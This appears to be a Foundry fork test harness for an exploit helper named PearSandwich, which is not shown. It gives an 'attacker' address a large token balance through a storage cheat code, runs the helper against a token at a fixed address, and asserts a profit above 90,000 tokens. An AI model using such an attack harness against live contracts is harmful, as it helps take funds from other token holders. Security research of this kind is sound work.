// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {PearSandwich} from "../src/PearSandwich.sol";
interface Vm { function store(address,bytes32,bytes32) external; function prank(address) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
contract BroadcastContractForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PEX=0x6a0b66710567b6beb81A71F7e9466450a91a384b;
    address constant ATTACKER=address(0xBEEF);
    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    function test_helper_atomic_max() public {
        uint256 X=3_487_284_981_892_253_910_316_606;
        vm.store(PEX, keccak256(abi.encode(ATTACKER,uint256(3))), bytes32(X));
        PearSandwich helper=new PearSandwich();
        vm.prank(ATTACKER);
        IERC20(PEX).approve(address(helper), X);
        vm.prank(ATTACKER);
        uint256 profit=helper.execute(X);
        emit log_named_uint("helper_profit_pex", profit);
        emit log_named_uint("helper_final_attacker_pex", IERC20(PEX).balanceOf(ATTACKER));
        require(profit>90_000e18,"profit too low");
        require(IERC20(PEX).balanceOf(address(helper))==0,"helper retained PEX");
    }
    function test_helper_reverts_on_loss() public {
        uint256 X=250_000e18;
        vm.store(PEX, keccak256(abi.encode(ATTACKER,uint256(3))), bytes32(X));
        PearSandwich helper=new PearSandwich();
        vm.prank(ATTACKER);
        IERC20(PEX).approve(address(helper), X);
        vm.prank(ATTACKER);
        bool reverted=false; string memory reason="";
        try helper.execute(X) {} catch Error(string memory r) { reverted=true; reason=r; } catch { reverted=true; reason="unknown"; }
        emit log_named_string("loss_reverted", reverted?"yes":"no");
        emit log_named_string("loss_reason", reason);
        require(reverted,"expected revert");
    }
}
